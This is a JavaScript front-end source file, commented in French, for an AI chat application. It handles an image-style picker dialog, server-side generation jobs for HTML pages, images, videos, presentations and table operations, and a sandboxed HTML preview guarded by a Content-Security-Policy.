        // {key,label,directive} ; la directive est ajoutée au prompt image côté serveur.
        const STYLES = (window.IMAGE_STYLES || []);
        // Le style par défaut de l'assistant (configuré en admin) est pré-sélectionné :
        // preset si la directive correspond, « Libre » si texte personnalisé, sinon « Aucun ».
        const stylePreset   = STYLES.find(s => s.directive === defaultStyle);
        const styleIsCustom = defaultStyle !== '' && !stylePreset;
        const selectedStyleKey = stylePreset ? stylePreset.key : (styleIsCustom ? 'free' : 'none');
        const currentStyleLabel = stylePreset ? stylePreset.label
            : (styleIsCustom ? t('Personnalisé') : t('Au choix de l\'IA'));
        // Puces masquées par défaut (divulgation progressive) : « Aucun » + presets + « Libre ».
        const styleChips = `
            <label class="illus-style-chip">
                <input type="radio" name="illus_style" value="none" ${selectedStyleKey === 'none' ? 'checked' : ''}>Aucun
            </label>`
            + STYLES.map(s => `
            <label class="illus-style-chip">
                <input type="radio" name="illus_style" value="${esc(s.key)}" ${s.key === selectedStyleKey ? 'checked' : ''}>${esc(s.label)}
            </label>`).join('')
            + `<label class="illus-style-chip">
                <input type="radio" name="illus_style" value="free" ${selectedStyleKey === 'free' ? 'checked' : ''}>Libre…
            </label>`;

        const overlay = document.createElement('div');
        overlay.className = 'modal';
        overlay.style.zIndex = '500';
        overlay.innerHTML = `
            <div class="illus-modal-box" role="dialog" aria-modal="true">
                <h3>Images du site</h3>
                <p class="illus-modal-sub">Générateur d'images :</p>
                <div class="illus-tool-list">${rowsHtml}</div>
                ${noneConnected ? '<p class="illus-modal-note">' + escHtml(t("Aucun générateur n'a de clé API enregistrée — la page utilisera des visuels de remplacement.")) + '</p>' : ''}
                <p class="illus-modal-sub">Style des images : <strong class="illus-style-current">${esc(currentStyleLabel)}</strong>
                    <button type="button" id="illusStyleToggle" class="illus-style-toggle">changer</button></p>
                <div class="illus-style-chips" id="illusStyleChips" style="display:none">${styleChips}</div>
                <input type="text" id="illusStyleFree" class="illus-style-free" value="${styleIsCustom ? esc(defaultStyle) : ''}" placeholder="Décris le style voulu (ex. aquarelle pastel, rétro années 80…)" maxlength="200" style="display:none">
                <div class="illus-modal-actions">
                    <button type="button" class="illus-btn-cancel" data-act="cancel">Annuler</button>
                    <button type="button" class="btn-primary" data-act="ok">Générer le site</button>
                </div>
            </div>`;

        const freeInput     = overlay.querySelector('#illusStyleFree');
        const styleChipsEl  = overlay.querySelector('#illusStyleChips');
        const styleToggleEl = overlay.querySelector('#illusStyleToggle');
        const chipsOpen = () => styleChipsEl.style.display !== 'none';
        const syncFree = () => {
            const isFree = overlay.querySelector('input[name="illus_style"]:checked')?.value === 'free';
            freeInput.style.display = (chipsOpen() && isFree) ? '' : 'none';
            if (chipsOpen() && isFree) freeInput.focus();
        };
        // Divulgation progressive : par défaut on génère avec le style de l'assistant ;
        // « changer » déplie les puces pour dévier ponctuellement.
        styleToggleEl.addEventListener('click', () => {
            const open = !chipsOpen();
            styleChipsEl.style.display = open ? '' : 'none';
            styleToggleEl.textContent = open ? 'replier' : 'changer';
            syncFree();
        });
        overlay.querySelectorAll('input[name="illus_style"]').forEach(r => r.addEventListener('change', syncFree));

        // « Aucun » (et un texte libre vide) renvoient le sentinel __none__ : côté serveur il
        // force « pas de style » et écrase le défaut admin (une valeur vide y retomberait dessus).
        const resolveStyle = () => {
            const sel = overlay.querySelector('input[name="illus_style"]:checked');
            if (!sel || sel.value === 'none') return '__none__';
            if (sel.value === 'free') return freeInput.value.trim() || '__none__';
            return (STYLES.find(s => s.key === sel.value) || {}).directive || '__none__';
        };

        const onKey = (e) => { if (e.key === 'Escape') close(null); };
        const close = (result) => { overlay.remove(); document.removeEventListener('keydown', onKey); resolve(result); };
        overlay.addEventListener('mousedown', (e) => { if (e.target === overlay) close(null); });
        overlay.querySelector('[data-act="cancel"]').addEventListener('click', () => close(null));
        overlay.querySelector('[data-act="ok"]').addEventListener('click', () => {
            const sel = overlay.querySelector('input[name="illus_image_tool"]:checked');
            close({ imageToolId: sel ? sel.value : null, style: resolveStyle() });
        });
        document.addEventListener('keydown', onKey);
        document.body.appendChild(overlay);
        overlay.querySelector('[data-act="ok"]').focus();
    });
}

// ---- Générations asynchrones (file de jobs) ----
// Un job vit CÔTÉ SERVEUR : changer de conversation, changer de page ou
// recharger n'interrompt plus rien. Le client s'y (ré)attache par EventSource,
// qui gère seul la reconnexion et le curseur (en-tête Last-Event-ID).
// (la map `activeJobs` est déclarée en tête de fichier, avec activeStreams)

// Comportements propres à chaque type de génération. Le socle (flux, erreurs,
// annulation, restauration) est commun ; seul le rendu diffère.
// type → { statusLabel(state), onEvent(state, json), onDone(state, json),
//          onRestore(state), onFail(state) }
const JOB_TYPES = {};
window.JOB_TYPES = JOB_TYPES;

function jobIsVisible(state) {
    return String(state.convId) === String(visibleConvId);
}

/** Le résultat arrive-t-il hors de la vue de l'utilisateur ? */
function jobNeedsNotification(cid) {
    return document.hidden || String(cid) !== String(visibleConvId);
}

/** Réveille le tiroir des générations (il poll sinon toutes les 10 s). */
function signalJobsChanged() {
    try { window.dispatchEvent(new Event('mia-jobs-changed')); } catch (_e) {}
}

function jobStatusLabel(state) {
    if (state.stopping) return t('Arrêt en cours…');
    const type = JOB_TYPES[state.type];
    return (type && type.statusLabel) ? type.statusLabel(state) : t('Génération en cours…');
}

/** Texte d'attente dans la bulle assistant (jamais de HTML injecté). */
function setJobStatus(el, label) {
    if (!el) return;
    // Le bandeau de phase générique ferait doublon avec ce libellé
    // (« Analyse de votre demande… » + « Construction de la présentation… »).
    const md = el.querySelector('.md-render');
    if (!md) return;
    let phase = md.querySelector(':scope > .stream-phase');
    if (!phase) {
        el.querySelector('.stream-phase')?.remove();
        phase = buildStreamPhaseEl('analyzing');
        md.textContent = '';
        md.appendChild(phase);
    }
    phase.querySelector('.stream-phase-label').textContent = label;
}

/** Titre lisible d'une conversation (toasts d'arrière-plan). */
function convTitleFor(cid) {
    const item = document.querySelector(`.conv-item[data-id="${String(cid)}"] .conv-title`)
              || document.querySelector(`.conv-item[data-id="${String(cid)}"]`);
    return (item?.textContent || '').trim() || t('une autre conversation');
}

/**
 * Ouvre (ou réutilise) le flux d'un job. Idempotent : appelé au lancement, au
 * retour sur la conversation et au chargement de la page.
 */
function attachJob(jobId, opts = {}) {
    const key = String(jobId);
    const existing = activeJobs.get(key);
    if (existing) {
        if (opts.el) existing.el = opts.el;
        return existing;
    }

    const state = {
        id: key,
        type: String(opts.type || 'html'),
        convId: String(opts.convId || ''),
        el: opts.el || null,
        data: opts.data || {},
        errorPayload: null,
        done: false,
        errors: 0,
        es: null,
    };
    activeJobs.set(key, state);

    const es = new EventSource(`/jobs/${key}/stream`);
    state.es = es;
    es.onmessage = (ev) => { state.errors = 0; handleJobEvent(state, ev.data); };
    es.onerror = () => {
        // EventSource se reconnecte tout seul (retry + Last-Event-ID) : on ne
        // ferme QUE si le job est déjà terminé, sinon on perdrait la fin du flux.
        if (state.done) { closeJob(state); return; }
        // Session expirée ou route injoignable : sans garde, EventSource
        // retenterait indéfiniment en silence. La génération, elle, continue
        // côté serveur — un rechargement la retrouvera.
        state.errors += 1;
        if (state.errors >= 6) {
            failJob(state, {
                kind: 'generic',
                title: t('Suivi interrompu'),
                message: t('Le suivi de la génération a été perdu. Rechargez la page pour le reprendre — elle continue côté serveur.'),
            });
        }
    };
    refreshSendStopUi();
    signalJobsChanged();
    return state;
}

function handleJobEvent(state, raw) {
    let json;
    try { json = JSON.parse(raw); } catch (_p) { return; }
    const type = JOB_TYPES[state.type] || {};

    if (json.quota_exceeded) {
        state.done = true;
        // Distingue un échec du JOB (quota, erreur) d'un suivi perdu côté
        // navigateur (failJob), où la génération continue côté serveur.
        state.serverError = true;
        if (jobIsVisible(state)) {
            if (type.onFail) type.onFail(state);
            state.el?.closest('.message')?.remove();
        }
        handleQuotaExceededPayload(json);
        return;
    }

    if (json.llm_error) {
        state.errorPayload = json.llm_error;
        state.serverError = true;
        if (jobIsVisible(state)) {
            if (type.onFail) type.onFail(state);
            if (state.el) renderInlineError(state.el, json.llm_error);
        } else {
            showToast(t('Génération interrompue dans « ') + convTitleFor(state.convId) + ' »', 'error');
        }
        return;
    }

    if (json.job_end) {
        // Arrêtée avant d'avoir rien produit : la bulle d'attente ne doit pas
        // tourner indéfiniment, elle dit que la génération est arrêtée.
        if (state.stopping && !state.done && !state.errorPayload && jobIsVisible(state) && state.el) {
            state.el.querySelector('.stream-phase')?.remove();
            state.el.dataset.raw = t('*[Génération arrêtée]*');
            finalizeAssistantMessage(state.el);
        }
        closeJob(state);
        return;
    }

    if (json.done) {
        state.done = true;
        applyQuotaStatus(json.quota_status || null);
        if (jobIsVisible(state)) {
            applyConversationCreditsTotal(json.conversation_credits_total || 0);
        }
        if (type.onDone) type.onDone(state, json);
        // Création finie (image, page web…) : la suite proposée la vise.
        if (jobIsVisible(state)) syncComposerSuggestion();
        return;
    }

    if (type.onEvent) type.onEvent(state, json);
}

/** Échec côté client (flux perdu) : la génération continue côté serveur. */
function failJob(state, payload) {
    state.errorPayload = payload;
    const type = JOB_TYPES[state.type] || {};
    if (jobIsVisible(state)) {
        if (type.onFail) type.onFail(state);
        if (state.el) renderInlineError(state.el, payload);
    }
    closeJob(state);
}

function closeJob(state) {
    state.done = true;
    try { state.es?.close(); } catch (_e) {}
    activeJobs.delete(state.id);
    signalJobsChanged();
    if (jobIsVisible(state)) {
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
    }
    refreshSendStopUi();
}

/**
 * Retour sur une conversation dont un job tourne encore : on recrée le
 * placeholder et on rebranche l'affichage. Le flux, lui, n'a jamais été coupé.
 */
function restoreJobPlaceholders(cidStr) {
    activeJobs.forEach((state) => {
        if (state.done || String(state.convId) !== String(cidStr)) return;
        const type = JOB_TYPES[state.type] || {};
        // Un type peut refuser la bulle d'attente (la présentation a son volet).
        if (type.noBubble !== true) {
            state.el = appendMessage('assistant', '', [], true);
            setJobStatus(state.el, jobStatusLabel(state));
            if (state.errorPayload) {
                renderInlineError(state.el, state.errorPayload);
                return;
            }
        }
        if (type.onRestore) type.onRestore(state);
        if (type.passive !== true) sendBtn.disabled = true;
    });
}

/**
 * Démarre une génération : enfile le job côté serveur puis s'attache à son
 * flux. Renvoie l'état du job, ou null si l'enfilage a échoué (l'erreur est
 * alors déjà rendue dans la bulle).
 */
async function startJob(url, formData, opts) {
    const { type, convId: cid, el, onQuota, onError, data } = opts;
    try {
        const response = await fetch(url, {
            method: 'POST',
            headers: { 'X-CSRF-Token': csrfToken },
            body: formData,
        });
        const payload = await response.json().catch(() => ({}));

        if (!response.ok) {
            if (response.status === 429 && handleQuotaExceededPayload(payload)) {
                if (onQuota) onQuota();
                return null;
            }
            throw new Error(payload.error || t('Erreur serveur ({code})', { code: response.status }));
        }
        if (!payload.job_id) throw new Error(t('La tâche de génération n\'a pas pu être créée.'));

        // Job accepté : le prompt est persisté côté serveur, brouillon purgé
        // (même point unique pour image / HTML / vidéo / carte).
        clearComposerDraft();
        return attachJob(payload.job_id, { type, convId: cid, el, data: { ...(data || {}), ...payload } });
    } catch (err) {
        if (onError) onError(err);
        return null;
    }
}

// ---- Type « html » : page HTML / site illustré ----
JOB_TYPES.html = {
    statusLabel: (state) => state.data.imgTotal
        ? t('🖼 Génération des images (') + state.data.imgDone + '/' + state.data.imgTotal + ')…'
        : t('🌐 Génération de la page HTML en cours…'),

    onEvent(state, json) {
        if (json.chunk) {
            state.data.rawHtml = (state.data.rawHtml || '') + json.chunk;
            if (jobIsVisible(state)) {
                if (!state.data.codeShown) { showHtmlViewerCode(''); state.data.codeShown = true; }
                const pre = document.getElementById('htmlViewerCodePre');
                if (pre) {
                    pre.textContent = state.data.rawHtml;
                    pre.parentElement.scrollTop = pre.parentElement.scrollHeight;
                }
            }
        }
        if (json.image_progress) {
            state.data.imgDone  = json.image_progress.done  || 0;
            state.data.imgTotal = json.image_progress.total || 0;
            if (jobIsVisible(state)) setJobStatus(state.el, jobStatusLabel(state));
        }
    },

    onDone(state, json) { finishHtmlJob(state, json); },
    onFail(state) { if (jobIsVisible(state)) closeHtmlViewer(); },

    onRestore(state) {
        if (state.errorPayload) return;
        openHtmlViewer(null, null, true);
        if (state.data.rawHtml) {
            showHtmlViewerCode('');
            state.data.codeShown = true;
            const pre = document.getElementById('htmlViewerCodePre');
            if (pre) pre.textContent = state.data.rawHtml;
        }
    },
};

async function finishHtmlJob(state, json) {
    let cleanHtml = cleanHtmlCode(state.data.rawHtml || '');
    // Illustré : le flux ne contient que les placeholders ; le HTML stocké
    // porte les src d'images résolus.
    if ((json.illustrated || state.data.illustrated || !cleanHtml) && json.msg_id) {
        try {
            const savedRes = await fetch(`/chat/message/${json.msg_id}/html`, {
                headers: { 'X-CSRF-Token': csrfToken },
            });
            const savedData = await savedRes.json().catch(() => ({}));
            cleanHtml = cleanHtmlCode(savedData.html || '');
        } catch (e) {
            // Laisser cleanHtml tel quel : la vue code montrera l'état réel reçu.
        }
    }

    // Conversation quittée entre-temps : la page est bien produite et
    // persistée, on se contente de le signaler.
    if (jobNeedsNotification(state.convId)) {
        notifyJobDone(t('Votre page HTML est prête.'), state.convId);
    }
    if (!jobIsVisible(state)) {
        showToast(t('Page HTML prête dans « ') + convTitleFor(state.convId) + ' »', 'success');
        return;
    }

    currentHtmlMsgId   = json.msg_id || null;
    currentHtmlContent = cleanHtml;
    switchToHtmlPreview(cleanHtml);

    if (state.el) {
        const md = state.el.querySelector('.md-render');
        if (md) md.innerHTML = '';
        state.el.classList.remove('streaming');
        state.el.insertAdjacentHTML('beforebegin', buildHtmlCard(json.msg_id, cleanHtml.length));
    }

    // Itération : le résumé des ajustements est déjà persisté côté serveur —
    // on l'affiche en direct sous la carte de page.
    if (json.summary) {
        appendMessage('assistant', json.summary, [], false, { messageId: json.summary_msg_id || null });
    }

    // L'outil qui a produit la page reste engagé de lui-même (mémoire de
    // conversation) : chaque message suivant l'améliore. On ne le ré-arme donc
    // PAS ici — l'utilisateur a pu l'éteindre pendant la génération, et le
    // rétablir contre son geste serait une régression.
    scrollBottom();
}

// ---- Type « image » ----
JOB_TYPES.image = {
    statusLabel: () => t('🎨 Génération en cours… (15–30 s)'),

    onDone(state, json) {
        if (jobNeedsNotification(state.convId)) {
            notifyJobDone(t('Votre image est prête.'), state.convId);
        }
        if (!jobIsVisible(state)) {
            showToast(t('Image prête dans « ') + convTitleFor(state.convId) + ' »', 'success');
            return;
        }
        const el = state.el;
        if (!el) return;
        const md = el.querySelector('.md-render');
        let html = `<div class="msg-image-wrap msg-image-generated">
            <img class="msg-image" src="${escHtml(json.image_url || '')}" alt="Image générée" loading="lazy">`;
        if (json.revised_prompt) {
            html += `<div class="msg-image-name" title="${escHtml(json.revised_prompt)}">✨ ${escHtml(json.revised_prompt.length > 80 ? json.revised_prompt.slice(0, 80) + '…' : json.revised_prompt)}</div>`;
        }
        html += '</div>';
        if (md) md.innerHTML = html;
        el.classList.remove('streaming');
        el.querySelector('.stream-phase')?.remove();
        // Identifiant du NOUVEAU message : une régénération a supprimé l'ancien.
        if (json.msg_id) {
            el.dataset.messageId = String(json.msg_id);
            el.closest('.message')?.setAttribute('data-message-id', String(json.msg_id));
        }
        // data-raw = markdown pour copier / historique
        el.dataset.raw = json.content || '';
        // Images de référence transmises (« D'après « logo.png » ») : même
        // ligne de trace qu'au rechargement (message.php) et que dans le chat.
        if (Array.isArray(json.actions) && json.actions.length) {
            renderActionTrace(el.closest('.msg-body'), json.actions);
        }
        // Recalcule les boutons d'action (Copier / Télécharger l'image), sinon
        // ceux du placeholder texte restent affichés jusqu'au rechargement.
        refreshAssistantActions(el.closest('.message'));
        scrollBottom();
    },
};

// ---- Type « video » ----
JOB_TYPES.video = {
    statusLabel: () => t('🎬 Génération vidéo en cours…'),
    onFail(state) { if (jobIsVisible(state)) closeVideoViewer(); },
    onRestore(state) { if (!state.errorPayload) openVideoViewer(null, null, true, null); },

    onDone(state, json) {
        if (jobNeedsNotification(state.convId)) {
            notifyJobDone(t('Votre vidéo est prête.'), state.convId);
        }
        if (!jobIsVisible(state)) {
            showToast(t('Vidéo prête dans « ') + convTitleFor(state.convId) + ' »', 'success');
            return;
        }
        const metaText = buildVideoMetaText(json.meta || null);
        const filename = json.filename || 'video.mp4';
        openVideoViewer(json.video_url, json.msg_id || null, false, metaText, filename);

        const el = state.el;
        if (el) {
            const md = el.querySelector('.md-render');
            if (md) md.innerHTML = '';
            el.classList.remove('streaming');
            el.dataset.raw = json.content || '';
            el.insertAdjacentHTML('beforebegin', buildVideoCard(json.msg_id, json.video_url, metaText, filename));
        }
        scrollBottom();
    },
};

// ---- Type « gamma » (présentation gamma.app) ----
// Pas de bulle d'attente : le message « ⏳ … lancée » persisté par le serveur
// joue ce rôle, et le message final ✅ est lui aussi persisté — le job ne sert
// ici qu'à l'afficher en direct et à notifier hors de la vue.
JOB_TYPES.gamma = {
    noBubble: true,
    // Suivi passif : le composer reste utilisable pendant les 1–3 minutes de
    // génération (l'arrêt du suivi passe par le tiroir des générations).
    passive: true,
    statusLabel: () => t('📽 Présentation Gamma en cours… (1–3 min)'),

    onDone(state, json) {
        if (!json.cancelled && jobNeedsNotification(state.convId)) {
            notifyJobDone(t('Votre présentation Gamma est prête.'), state.convId);
        }
        if (!jobIsVisible(state)) {
            if (!json.cancelled) {
                showToast(t('Présentation prête dans « ') + convTitleFor(state.convId) + ' »', 'success');
            }
            return;
        }
        if (json.content) {
            appendMessage('assistant', json.content);
            scrollBottom();
        }
    },
};

// ---- Type « native_deck » (présentation ou classeur réalisés par le modèle) ----
// Le message d'attente porte une CARTE de réalisation (NativeDeckRun) : le job
// la réécrit à la fin — prête, ou arrêtée — et le flux en apporte le nouvel
// état tout rendu (`run_html`), qui remplace la carte sur place.
JOB_TYPES.native_deck = {
    noBubble: true,
    passive: true,
    statusLabel: () => t('✨ Le modèle réalise le fichier… (1–3 min)'),

    onDone(state, json) {
        if (!json.cancelled && jobNeedsNotification(state.convId)) {
            notifyJobDone(t('Votre fichier est prêt.'), state.convId);
        }
        if (!jobIsVisible(state)) {
            if (!json.cancelled) {
                showToast(t('Fichier prêt dans « ') + convTitleFor(state.convId) + ' »', 'success');
            }
            return;
        }
        if (json.run_html && window.MiaNativeRun?.replace(json.msg_id, json.run_html, { justDone: !json.cancelled })) {
            return;
        }
        if (json.content) {
            appendMessage('assistant', json.content, [], false, { messageId: json.msg_id || null, runHtml: json.run_html || '' });
            scrollBottom();
        }
    },

    // Échec du job (quota au démarrage, erreur du fournisseur) : la carte
    // cesse de tourner, et la cause — que le serveur a laissée dans le fil —
    // s'affiche dessous sans attendre un rechargement. Un suivi perdu côté
    // navigateur n'est pas un échec : la réalisation continue.
    onFail(state) {
        if (!state.serverError || !jobIsVisible(state)) return;
        window.MiaNativeRun?.fail(state.id);
        const p = state.errorPayload;
        if (p && (p.title || p.message)) {
            appendMessage('assistant', '⚠️ ' + [p.title, p.message].filter(Boolean).join('\n\n'));
            scrollBottom();
        }
    },
};

// ---- Type « mybrain_feed » (texte proposé au cerveau MyBrain) ----
// Même contrat que « gamma » : le message « ⏳ … transmis » et le message
// final sont persistés par le serveur, le job ne sert qu'à l'afficher en
// direct et à notifier hors de la vue.
JOB_TYPES.mybrain_feed = {
    noBubble: true,
    passive: true,
    statusLabel: () => t('🧠 Analyse par le cerveau MyBrain en cours…'),

    onDone(state, json) {
        if (!json.cancelled && jobNeedsNotification(state.convId)) {
            notifyJobDone(t('Le cerveau MyBrain a analysé votre texte.'), state.convId);
        }
        if (!jobIsVisible(state)) {
            if (!json.cancelled) {
                showToast(t('Texte analysé par MyBrain dans « ') + convTitleFor(state.convId) + ' »', 'success');
            }
            return;
        }
        if (json.content) {
            appendMessage('assistant', json.content);
            scrollBottom();
        }
    },
};

// ---- Type « table_mission » (opération de fond sur une table de travail) ----
// Enrichissement de chaque ligne, ou une action par ligne : menée par le
// worker après l'accord donné sur la carte. Même contrat que « gamma » — le
// message « ⏳ … en cours » et le bilan sont persistés par le serveur — plus
// une ligne d'avancement (« 120 lignes sur 800… ») posée SOUS le message de
// lancement, hors de son contenu : ni copiée, ni exportée.
function paintMissionProgress(mission) {
    if (!mission || !mission.msg_id) return;
    const msg = document.querySelector(`#chatMessages .message[data-message-id="${Number(mission.msg_id)}"]`);
    const content = msg?.querySelector('.msg-content');
    if (!content) return;
    let line = msg.querySelector('.mission-progress');
    if (!line) {
        line = document.createElement('div');
        line.className = 'mission-progress';
        line.setAttribute('role', 'status');
        line.innerHTML = '<span class="mission-progress-bar"><span></span></span><span class="mission-progress-text"></span>';
        content.insertAdjacentElement('afterend', line);
    }
    const total = Number(mission.total) || 0;
    const done = Math.min(total, Number(mission.done) || 0);
    line.querySelector('.mission-progress-bar > span').style.width = (total > 0 ? Math.round(done * 100 / total) : 0) + '%';
    line.querySelector('.mission-progress-text').textContent = String(mission.text || '');
}

JOB_TYPES.table_mission = {
    noBubble: true,
    // Le composer reste utilisable : l'opération peut durer plusieurs minutes
    // (l'arrêt passe par le tiroir des générations).
    passive: true,
    statusLabel: () => t('Opération en cours sur une table…'),

    onEvent(state, json) {
        if (json.mission && jobIsVisible(state)) paintMissionProgress(json.mission);
    },

    onDone(state, json) {
        document.querySelectorAll('#chatMessages .mission-progress').forEach((el) => el.remove());
        if (!json.cancelled && jobNeedsNotification(state.convId)) {
            notifyJobDone(t('L’opération sur votre table est terminée.'), state.convId);
        }
        if (!jobIsVisible(state)) {
            if (!json.cancelled) {
                showToast(t('Opération terminée dans « ') + convTitleFor(state.convId) + ' »', 'success');
            }
            return;
        }
        if (json.content && !(json.msg_id && document.querySelector(`#chatMessages .message[data-message-id="${Number(json.msg_id)}"]`))) {
            appendMessage('assistant', json.content, [], false, { messageId: json.msg_id || null, tablesHtml: json.tables?.html || '' });
            scrollBottom();
        }
        // La table vient d'être complétée : le volet ouvert la relit.
        if (json.tables) window.MiaTables?.afterTurn(null, json.tables);
        // Table permanente enrichie sans copie : la carte qui propose d'y
        // écrire les valeurs est rattachée au bilan — on la fait venir.
        if (json.card) window.miaSyncConversation?.();
    },

    // Échec de l'opération : la ligne d'avancement ne reste pas figée, et la
    // cause — que le serveur a laissée dans le fil — s'affiche sans attendre
    // un rechargement. Un suivi perdu côté navigateur n'est pas un échec :
    // l'opération continue.
    onFail(state) {
        if (!state.serverError || !jobIsVisible(state)) return;
        document.querySelectorAll('#chatMessages .mission-progress').forEach((el) => el.remove());
        const p = state.errorPayload;
        if (p && (p.title || p.message)) {
            appendMessage('assistant', '⚠️ ' + [p.title, p.message].filter(Boolean).join('\n\n'));
            scrollBottom();
        }
    },
};

async function generateHtml(prompt, toolId, imageToolId = null, imageStyle = '') {
    if (!convId()) {
        if (!await createConversation()) return;
    }
    const cid = String(convId());

    appendMessage('user', prompt);
    msgInput.value = '';
    msgInput.style.height = 'auto';
    sendBtn.disabled = true;
    clearFiles();

    // Ouvre le viewer en mode loading
    openHtmlViewer(null, null, true);

    // Placeholder dans le chat
    const assistantEl = appendMessage('assistant', '', [], true);
    setJobStatus(assistantEl, t('🌐 Génération de la page HTML en cours…'));

    const fd = new FormData();
    fd.append('message', prompt);
    fd.append('tool_id', toolId);
    if (imageToolId) fd.append('image_tool_id', imageToolId);
    if (imageStyle) fd.append('image_style', imageStyle);

    // La requête n'attend plus la génération : elle enfile un job et rend la
    // main immédiatement.
    await startJob(`/chat/${cid}/generate-html`, fd, {
        type: 'html',
        convId: cid,
        el: assistantEl,
        // Retenu pour ré-armer exactement CET outil en fin de génération
        // (mode itération du composer).
        data: { toolId },
        onQuota: () => {
            assistantEl.closest('.message')?.remove();
            closeHtmlViewer();
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        },
        onError: (err) => {
            closeHtmlViewer();
            renderInlineError(assistantEl, {
                kind: 'generic',
                title: t('Génération impossible'),
                message: err && err.message ? err.message : t('La page HTML n\'a pas pu être générée. Réessayez.'),
            });
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        },
    });
}

async function generateVideo(prompt, toolId, videoOptions = null) {
    if (!convId()) {
        if (!await createConversation()) return;
    }
    const cid = String(convId());

    appendMessage('user', prompt);
    msgInput.value = '';
    msgInput.style.height = 'auto';
    sendBtn.disabled = true;
    clearFiles();

    openVideoViewer(null, null, true, null);

    const assistantEl = appendMessage('assistant', '', [], true);
    setJobStatus(assistantEl, t('🎬 Génération vidéo en cours…'));

    const fd = new FormData();
    fd.append('message', prompt);
    fd.append('tool_id', toolId);
    if (videoOptions && typeof videoOptions === 'object') {
        if (videoOptions.model)   fd.append('video_model', videoOptions.model);
        if (videoOptions.seconds) fd.append('video_seconds', videoOptions.seconds);
        if (videoOptions.size)    fd.append('video_size', videoOptions.size);
        if (videoOptions.format)  fd.append('video_format', videoOptions.format);
    }

    // Image de référence pour la génération vidéo
    if (videoOptions?.image?.file instanceof File && videoOptions.image.role !== 'none') {
        fd.append('video_image', videoOptions.image.file);
        fd.append('video_image_role', videoOptions.image.role);
    }

    await startJob(`/chat/${cid}/generate-video`, fd, {
        type: 'video',
        convId: cid,
        el: assistantEl,
        onQuota: () => {
            assistantEl.closest('.message')?.remove();
            closeVideoViewer();
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        },
        onError: (err) => {
            closeVideoViewer();
            renderInlineError(assistantEl, {
                kind: 'generic',
                title: t('Génération impossible'),
                message: err && err.message ? err.message : t('La vidéo n\'a pas pu être générée. Réessayez.'),
            });
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        },
    });
}

function cleanHtmlCode(raw) {
    let s = String(raw || '').trim();

    // Mode modification : le résumé des ajustements (RESUME_MODIFICATIONS)
    // voyage après </html>. Le serveur le retire avant persistance ; ce filet
    // couvre le flux brut encore en mémoire côté client.
    const sumM = s.match(/[*_]{0,3}R[ÉE]SUM[ÉE]?[ _]MODIFICATIONS[\s*_]*:/i);
    if (sumM && !/<html\b|<!doctype\s+html\b/i.test(s.slice(sumM.index + sumM[0].length))) {
        s = s.slice(0, sumM.index).trim();
    }

    const fenced = s.match(/```(?:html|htm)?\s*([\s\S]*?)\s*```/i);
    if (fenced && fenced[1]) {
        s = fenced[1].trim();
    } else {
        s = s.replace(/^```(?:html|htm)?\s*/i, '');
        s = s.replace(/\s*```\s*$/i, '');
    }

    const doctypeMatch = s.match(/<!doctype\s+html\b[\s\S]*$/i);
    if (doctypeMatch) {
        s = doctypeMatch[0].trim();
    }
    const htmlDocMatch = s.match(/<html\b[\s\S]*<\/html>/i);
    if (htmlDocMatch) {
        s = htmlDocMatch[0].trim();
    }

    if (!/^\s*</.test(s)) {
        const firstTagPos = s.indexOf('<');
        if (firstTagPos >= 0) {
            s = s.slice(firstTagPos).trim();
        }
    }

    return s.trim();
}

const HTML_PREVIEW_GUARD_STYLE = `<style id="myllm-preview-guard" data-mia-editor>
html, body {
    margin: 0;
    padding: 0;
    width: 100%;
    max-width: 100%;
    overflow-x: hidden;
}
*, *::before, *::after {
    box-sizing: border-box;
}
body {
    overflow-wrap: break-word;
}
img, video, canvas, svg, iframe {
    max-width: 100%;
    height: auto;
}
pre {
    max-width: 100%;
    overflow: auto;
}
</style>`;

// Étanchéité réseau de l'aperçu : la page tourne dans une iframe sandboxée (origine
// opaque, déjà isolée du DOM de l'app). La CSP scelle les CANAUX D'EXFILTRATION
// (connect-src 'none' → pas de fetch/XHR/WebSocket ; form-action 'none' ; base-uri
// 'none' ; img-src verrouillé sur les images générées PAR MIA + data:/blob: → pas de
// beacon image vers un tiers ; pas d'allow-top-navigation sur la sandbox). En revanche
// on AUTORISE le chargement de feuilles de style / scripts / polices depuis une courte
// liste de CDN statiques de confiance (Tailwind, jsDelivr, cdnjs, unpkg, Google Fonts) :
// les LLM produisent fréquemment des pages qui en dépendent, et sans ça le CSS n'était
// pas chargé → page nue dans le volet droit. Ces CDN ne servent que des assets publics
// et ne reçoivent aucune donnée utilisateur (connect-src reste 'none'). Injectée
// UNIQUEMENT dans l'aperçu : le HTML téléchargé reste fidèle (images ré-embarquées en
// data-URI côté serveur). img-src accepte aussi https: : l'éditeur de l'aperçu permet
// d'insérer une image par URL externe — les canaux actifs (connect-src, form-action)
// restent scellés. Les nœuds injectés portent data-mia-editor → retirés par l'éditeur
// avant sauvegarde (le HTML persisté reste fidèle).
// NB : la page de partage (share.js), la galerie « Mes créations » (creations.js) et
// l'aperçu des pages web d'un workflow (html-preview.js : historique, exécution)
// répliquent GUARD_STYLE + CSP — à synchroniser.
const HTML_PREVIEW_CDN = 'https://cdn.tailwindcss.com https://cdn.jsdelivr.net https://cdnjs.cloudflare.com https://unpkg.com';
const HTML_PREVIEW_CSP = `<meta http-equiv="Content-Security-Policy" data-mia-editor content="default-src 'none'; img-src ${location.origin}/assets/img/generated/ https: data: blob:; font-src data: https://fonts.gstatic.com https://cdn.jsdelivr.net https://cdnjs.cloudflare.com; style-src 'unsafe-inline' data: https://fonts.googleapis.com ${HTML_PREVIEW_CDN}; script-src 'unsafe-inline' 'unsafe-eval' blob: ${HTML_PREVIEW_CDN}; media-src data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'">`;

function ensureHtmlPreviewGuards(rawHtml) {
    let doc = String(rawHtml || '').trim();
    const baseHead = '<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">';

    if (!doc) {
        return `<!DOCTYPE html><html><head>${HTML_PREVIEW_CSP}${baseHead}${HTML_PREVIEW_GUARD_STYLE}</head><body></body></html>`;
    }

    if (!/<html\b/i.test(doc)) {
        return `<!DOCTYPE html><html><head>${HTML_PREVIEW_CSP}${baseHead}${HTML_PREVIEW_GUARD_STYLE}</head><body>${doc}</body></html>`;
    }

